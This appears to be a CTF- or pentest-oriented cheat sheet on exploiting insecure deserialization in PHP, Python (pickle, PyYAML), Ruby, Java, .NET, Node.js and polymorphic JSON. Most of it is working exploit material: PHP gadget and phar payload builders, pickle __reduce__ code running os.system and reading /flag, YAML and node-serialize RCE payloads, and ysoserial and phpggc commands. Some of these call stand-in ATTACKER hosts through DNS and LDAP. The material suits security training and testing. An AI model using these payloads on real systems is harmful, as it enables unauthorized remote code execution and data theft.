# Deserialization

Insecure deserialization happens when user-controlled data is reconstructed into objects or executable structures. Even if the deserialized object is rejected by a type check, magic methods, destructors, or callbacks may already have run.

Use this page when a cookie, request body, cache entry, queue message, or token is binary/base64 serialized data.

## Identify The Format

Decode and inspect the first bytes:

```bash
echo 'BASE64_OR_HEX_DATA' | base64 -d | xxd
python -m pickletools payload.bin
```

Common signatures:

```text
PHP serialize      O:4:"User":... or a:1:{...}
Python pickle      \x80\x04\x95... or base64 gASV...
Java               ac ed 00 05 (base64 rO0AB...)
.NET BinaryFormatter 00 01 00 00 00 ff ff ff ff (base64 AAEAAAD/////)
Ruby Marshal       04 08 (base64 BAh...)
Node serialize     {"key":"_$$ND_FUNC$$_function(){...}()"}
YAML               !!python/object/apply:os.system ["id"]
```

Error messages, stack traces, response timing, and source code (`unserialize`, `pickle.loads`, `ObjectInputStream`, `BinaryFormatter`, `Marshal.load`) confirm the sink.

## PHP Serialized Cookie / Autoload Gadget

Use when a cookie/body is `base64(serialize($obj))` and the app calls `unserialize()` before checking the final type. Even if the function returns a default object unless `instanceof ExpectedClass`, destructors of any successfully unserialized autoloaded class still run at request shutdown.

Look for:

```php
$value = unserialize(base64_decode($_COOKIE["COOKIE_NAME"]));
return $value instanceof ExpectedClass ? $value : new ExpectedClass();

class SomeAutoloadedClass {
    function __destruct() {
        assert("safe_func('{$this->controlled}', SAFE_CONST)");
    }
}
```

Generic payload builder:

```php
<?php
final class SomeAutoloadedClass {
    public string $controlled;
    function __construct($x) { $this->controlled = $x; }
}

// Close the quoted string inside the sink, execute, then make expression valid.
$injection = "') || system('cat /flag*') || safe_func('x";
echo base64_encode(serialize(new SomeAutoloadedClass($injection))), "\n";
```

Send it as the serialized cookie:

```http
Cookie: COOKIE_NAME=BASE64_SERIALIZED_OBJECT
```

Notes:

```text
__destruct still executes even if the object is later rejected by instanceof.
PHP 7 assert("string") evaluates the string as PHP code when zend.assertions=1.
Typed public properties can still be set by serialize if the type matches.
Autoload means classes outside the main file can become gadgets.
```

### PHP Object Basics

Serialized object:

```text
O:4:"User":2:{s:4:"name";s:5:"admin";s:4:"role";s:5:"admin";}
```

Property visibility encoding:

```text
public     s:4:"role"
protected  s:7:"\0*\0role"
private    s:10:"\0User\0role"
```

Magic methods that can become gadgets:

```text
__wakeup()      runs on unserialize
__unserialize() PHP 7.4+ unserialize hook
__destruct()    runs when object is destroyed
__toString()    runs when object is used as a string
__call()        runs on undefined method calls
__callStatic()  runs on undefined static calls
__get()         runs on inaccessible property read
__set()         runs on inaccessible property write
__invoke()      runs when object is called as a function
__isset()       runs on isset()/empty()
```

Use `phpggc` for known framework and library gadgets:

```bash
phpggc -l
phpggc Laravel/RCE1 system id
phpggc -b Laravel/RCE1 system id
phpggc -u Monolog/RCE1 system 'cat /flag*'
```

`-b` gives base64, `-u` URL-encodes. Adjust chain and class names to libraries present in the target (`composer.json` or source leaks).

### PHP Phar Metadata

When `phar://` is reachable through a file operation (`file_exists`, `filesize`, `getimagesize`, `md5_file`, etc.), a Phar archive's metadata is unserialized:

```php
<?php
class FileHandler { public $cmd = "id"; }

$p = new Phar("pwn.phar");
$p->startBuffering();
$p->addFromString("x.txt", "x");
$p->setMetadata(new FileHandler());
$p->setStub("GIF89a<?php __HALT_COMPILER(); ?>");
$p->stopBuffering();
```

Generate with write access to Phar metadata enabled:

```bash
php -d phar.readonly=0 make.phar.php
mv pwn.phar pwn.jpg
```

Trigger through a path such as:

```text
phar://uploads/pwn.jpg/x.txt
```

The exact gadget depends on classes loaded by the app, and Phar metadata behavior varies by PHP version/config. Also test `phar://` in `include`, `file_get_contents`, `unlink`, image checks, and archive tools.

## Python Pickle RCE

Use when a cookie/body/session is base64 pickle and the server loads it with `pickle.loads`.

```python
import base64
import os
import pickle

class R:
    def __reduce__(self):
        return (os.system, ("id",))

print(base64.b64encode(pickle.dumps(R())).decode())
```

```http
Cookie: session=BASE64_PICKLE
```

Read the flag through `subprocess.check_output` when the deserialized return value is reflected:

```python
import base64
import pickle
import subprocess

class R:
    def __reduce__(self):
        return (subprocess.check_output, (["cat", "/flag"],))

print(base64.b64encode(pickle.dumps(R())).decode())
```

Inspect unknown payloads with `pickletools`:

```bash
python -m pickletools payload.bin
```

Pickle opcodes to look for: `GLOBAL` (`c`), `STACK_GLOBAL` (`\x93`), `REDUCE` (`R`), `BUILD` (`b`). A restricted unpickler that overrides `find_class` may still allow gadgets already imported by the application. Test common callables: `os.system`, `os.popen`, `subprocess.check_output`, `builtins.eval`, `builtins.exec`.

## Python YAML

Unsafe PyYAML loaders (`yaml.load` without `SafeLoader`, `yaml.unsafe_load`, `yaml.full_load` on older versions) can construct Python objects:

```yaml
!!python/object/apply:os.system ["id"]
```

```yaml
!!python/object/apply:subprocess.check_output
- ["cat", "/flag"]
```

Other shapes:

```yaml
!!python/object/apply:os.popen ["cat /flag*"]
!!python/object/new:subprocess.Popen [["id"]]
```

`yaml.safe_load` blocks these tags. If a web app accepts YAML uploads, config imports, or serialized cookies with `!!python/`, test it.

## Ruby Marshal

Ruby's `Marshal.load` on user data is unsafe. Raw data starts with `\x04\x08`:

```ruby
data = "\x04\x08..."
Marshal.load(data)
```

Look for `Marshal.load`, `Marshal.restore`, Rails cookies/cache using Marshal, and Redis/queue values. Gadgets come from loaded gems/app classes (`Gem::Installer`, `Gem::RequestSet`, `ERB`, `ActiveSupport` chains vary by Ruby/Rails version). Capture the bytes, parse them, and match classes already present in the app; use `Marshal.dump` locally to build a matching object graph.

## Java Deserialization

Magic bytes:

```text
ac ed 00 05
```

Base64 often starts with `rO0AB`. Find sinks such as `ObjectInputStream.readObject`, `XMLDecoder`, RMI/JMX endpoints, and `Content-Type: application/x-java-serialized-object`.

`ysoserial` payload generation:

```bash
java -jar ysoserial.jar CommonsCollections1 'id' | base64 | tr -d '\n'
java -jar ysoserial.jar CommonsCollections4 'cat /flag*' > payload.bin
java -jar ysoserial.jar URLDNS 'http://ATTACKER/' > dns.ser
```

`URLDNS` is useful for confirming deserialization because it triggers a DNS lookup without needing a command gadget.

Common gadget families (pick based on libraries in the app):

```text
CommonsCollections1..7
CommonsBeanutils1
Spring1 / Spring2
Groovy1
Hibernate1 / Hibernate2
JRMPClient / JRMPListener
```

JRMP listener for exploiting outbound lookup gadgets:

```bash
java -jar ysoserial.jar JRMPListener 1099
```

Also check `Content-Type: application/x-java-serialized-object` bodies, Java session cookies, RMI registries, and JMX/RMI endpoints.

## .NET Deserialization

BinaryFormatter payloads are often base64 beginning with `AAEAAAD/////`. Dangerous sinks include:

```text
BinaryFormatter.Deserialize
LosFormatter
ObjectStateFormatter / ViewState
NetDataContractSerializer
SoapFormatter
DataSet XML
```

`ysoserial.net` examples:

```powershell
ysoserial.exe -f BinaryFormatter -g TypeConfuseDelegate -c "cmd /c calc" -o base64
ysoserial.exe -f LosFormatter -g TypeConfuseDelegate -c "whoami" -o base64
ysoserial.exe -f ObjectStateFormatter -g TypeConfuseDelegate -c "whoami" -o base64
```

ASP.NET ViewState (`__VIEWSTATE`) is a common target. If `machineKey` validation/decryption keys leak from `web.config` or another file, use `ysoserial.net` ViewState mode with `-p ViewState` and the matching keys/algorithm to forge a payload. Check whether ViewState MAC is disabled or keys are default/static.

JSON.NET with `TypeNameHandling.All` or `TypeNameHandling.Auto` can also be exploitable via `$type` fields; look for `$type` in request/response JSON and test known JSON.NET gadgets with `ysoserial.net -f Json.Net`.

## Node.js Deserialization

`node-serialize` with `unserialize()` evaluates functions prefixed with `_$$ND_FUNC$$_`:

```json
{"rce":"_$$ND_FUNC$$_function(){require('child_process').execSync('id')}()"}
```

Base64-encode the JSON if it arrives in a cookie or session value:

```bash
printf '%s' '{"rce":"_$$ND_FUNC$$_function(){require(\"child_process\").execSync(\"id\")}()"}' | base64 -w0
```

Other libraries with unsafe behavior:

```text
serialize-to-js
funcster
cryo (older versions)
js-yaml unsafe load
JSON.parse with a dangerous reviver / eval
```

Look for `node-serialize`, `serialize.unserialize`, base64 cookies, and JSON bodies containing `_$$ND_FUNC$$_` or function source.

## JSON Polymorphic Deserialization

Some JSON libraries instantiate classes based on type metadata:

```json
{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://ATTACKER:1389/x","autoCommit":true}
```

```json
{"@class":"...","@type":"..."}
```

Targets:

- **Jackson** with default typing enabled (`enableDefaultTyping`, `activateDefaultTyping`): look for `@class`, `@type`, `["class.Name", {...}]` wrappers.
- **Fastjson** with `autoType` enabled (older versions): `@type` payloads, JNDI/`JdbcRowSetImpl`, `TemplatesImpl`.
- **PHP** JSON is usually safe; type juggling lives on the [PHP](php.md) page.

Use matching gadget libraries and test with local tooling before sending.

## Tools

- [phpggc](https://github.com/ambionics/phpggc) — PHP gadget chains and encoders
- [ysoserial](https://github.com/frohoff/ysoserial) — Java gadget chains
- [ysoserial.net](https://github.com/pwntester/ysoserial.net) — .NET gadget chains
- [marshalsec](https://github.com/mbechler/marshalsec) — Java JSON/YAML/JNDI marshalling gadgets
- `pickletools`, `xxd`, Burp Suite Repeater/Decoder

## Checklist

1. Decode the value and identify the serialization format from magic bytes.
2. Find the sink (`unserialize`, `pickle.loads`, `ObjectInputStream`, `BinaryFormatter`, `Marshal.load`, `node-serialize`).
3. Check whether the object is type-checked after deserialization and whether magic methods/destructors run anyway.
4. Match available classes/libraries; use `phpggc`/`ysoserial`/`ysoserial.net` or a custom `__reduce__`/`__destruct` gadget.
5. Confirm with a DNS/HTTP callback or benign sleep before switching to flag read/command execution.
6. Check alternate entry points: cookies, query params, headers, base64 wrappers, `phar://`, cache, and import files.

## References

- [PortSwigger: Insecure deserialization](https://portswigger.net/web-security/deserialization)
- [HackTricks: Deserialization](https://book.hacktricks.wiki/en/pentesting-web/deserialization/index.html)
- [PayloadsAllTheThings: Insecure Deserialization](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Insecure%20Deserialization)
- [OWASP: Deserialization Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html)
